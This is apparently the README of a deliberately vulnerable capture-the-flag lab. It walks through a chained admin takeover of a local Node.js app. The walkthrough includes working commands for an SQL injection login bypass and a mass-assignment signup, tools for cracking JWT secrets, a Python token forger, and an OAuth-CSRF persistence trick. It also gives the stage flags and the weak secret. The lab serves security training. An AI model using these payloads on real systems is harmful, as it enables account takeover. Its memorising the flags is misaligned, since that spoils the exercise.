# SocialConnect — Boss App

**Category:** 01-auth (Login/Signup)
**Stack:** Node.js / Express / sql.js
**Port:** 9000

---

## Scenario

SocialConnect is a fast-growing social SaaS platform. Their dev team has been shipping fast and their auth code shows it. You're doing a black-box assessment — you only know the base URL. No credentials, no source code.

Your objective: **full admin account takeover with persistent access**, even surviving a password reset.

There are **4 distinct vulnerabilities** to chain. Each one on its own is interesting — chained together, they get you full control.

---

## Starting Point

```bash
chmod +x run.sh
./run.sh   # port 9000
```

Visit: `http://localhost:9000`

Point Burp Suite at your browser before you start — every request matters.

---

## Tools to Use

- **Burp Suite** (Proxy + Repeater) — for intercepting and modifying every step
- **jwt_tool** — `python3 jwt_tool.py <token> -C -d wordlists/jwt-secrets.txt`
- **hashcat** — `hashcat -m 16500 token.txt wordlists/jwt-secrets.txt`
- **curl** — for scripting stages once you've confirmed them manually

---

## Attack Stages

Work through these in order. Each stage unlocks the next.

### Stage 1 — Recon

You know there's a login form. You know nothing about which accounts exist.

**Objective:** Confirm that an account named `admin` exists.

**Flag:** No flag here — this is pure recon. Confirmation is in the error messages.

**Hints:**
1. Try logging in with a completely made-up username. Note the exact error message.
2. Try logging in with `admin` and a wrong password. Compare the error message.

---

### Stage 2 — Initial Access

You know `admin` exists. Now get in.

**Objective:** Reach the `/admin` panel.

**Two paths exist** — either one works:

**Path A — SQL Injection:**
The login form builds its SQL query with raw string concatenation. No parameterization.

```bash
# Confirm the injection point:
curl -s -X POST http://localhost:9000/login \
  -d "username=admin'--&password=x" -v 2>&1 | grep -i location

# Then visit /admin
```

**Path B — Mass Assignment:**
The JSON signup API at `/api/signup` spreads the entire request body onto the new user object.

```bash
curl -X POST http://localhost:9000/api/signup \
  -H "Content-Type: application/json" \
  -d '{"username":"attacker","email":"a@x.com","password":"x","role":"admin"}'
```

**Flag (Stage 2):** `SC{sqli_mass_assign_got_admin_access_stage2}`
Appears in the Admin panel once you reach it.

---

### Stage 3 — Privilege Escalation

You're admin — but there's a `/superadmin` endpoint that requires a JWT with `role: superadmin`. Your current JWT says `role: admin`.

**Objective:** Forge a `superadmin` JWT to access `/superadmin`.

1. Visit `/settings` or `/api/token` to get your current JWT.
2. The JWT uses HS256. Grab it and crack the signing secret:

```bash
# With jwt_tool:
python3 jwt_tool.py <your JWT> -C -d wordlists/jwt-secrets.txt

# With hashcat:
hashcat -m 16500 <your JWT> wordlists/jwt-secrets.txt
```

3. With the cracked secret, forge a new token with `role: superadmin`:

```bash
python3 -c "
import hmac, hashlib, base64, json, time

def b64url(d): return base64.urlsafe_b64encode(json.dumps(d).encode()).rstrip(b'=').decode()

secret = '<cracked secret>'
h = {'alg':'HS256','typ':'JWT'}
p = {'username':'admin','role':'superadmin','iat': int(time.time())}
si = f'{b64url(h)}.{b64url(p)}'.encode()
sig = hmac.new(secret.encode(), si, hashlib.sha256).digest()
print(si.decode() + '.' + base64.urlsafe_b64encode(sig).rstrip(b'=').decode())
"
```

4. Use the forged token:

```bash
curl http://localhost:9000/superadmin \
  -H "Authorization: Bearer <forged token>"
```

**Flag (Stage 3):** `SC{jwt_secret_cracked_superadmin_forged_stage3}`
Visible in the `/superadmin` panel.

---

### Stage 4 — Persistent Access (OAuth CSRF)

You have admin now, but if the admin resets their password you're locked out. Make your access permanent.

**Objective:** Link YOUR own Google identity to the admin account, so you can log in even after a password change.

The `/oauth/callback` endpoint:
- Links a `google_id` to whatever session cookie is present in the request
- **Never checks a `state` parameter** — there is no CSRF protection

**The attack:**
1. While logged in as admin (session cookie active), craft a direct callback URL:

```bash
curl -b admin_cookies.txt \
  "http://localhost:9000/oauth/callback?code=ANYTHING&google_id=attacker@gmail.com"
```

2. This silently links `attacker@gmail.com` to the admin account.

3. Now log in as the attacker via Google — even without knowing the admin password:

```bash
curl -c final_cookies.txt \
  "http://localhost:9000/oauth/callback?code=ANYTHING&google_id=attacker@gmail.com"

curl -b final_cookies.txt http://localhost:9000/admin
```

**FINAL FLAG:** `SC{full_chain_complete_oauth_csrf_persistence_gg}`

---

## Chain Summary

```
[Recon]         Username enumeration → confirm admin exists
    ↓
[Initial Access] SQLi login bypass OR mass-assignment signup → admin role
    ↓
[Escalation]    JWT weak secret cracked → forge superadmin token → see platform secrets
    ↓
[Persistence]   OAuth CSRF (no state param) → link own Google identity to admin account
    ↓
[Owned]         Log in via your own Google account → full, persistent admin access
```

---

## What's Actually Vulnerable

| Bug | Location | Class |
|-----|----------|-------|
| User enumeration | `POST /login` — different error for invalid user vs wrong password | OWASP A07 |
| SQL injection | `POST /login` — raw string concatenation into SQL query | OWASP A03 |
| Mass assignment | `POST /api/signup` — `{ role: 'user', ...body }` | OWASP A08 |
| JWT weak secret | `signJwt()` — HS256 with `sc2024!` as the HMAC key | OWASP A02 |
| OAuth CSRF | `GET /oauth/callback` — no state param, links identity to current session | OWASP A01 |

---

## Progress Check

```bash
curl -s -b your_cookies.txt http://localhost:9000/api/chain-status
```

Returns your current role, linked Google account, and hints for the next step.
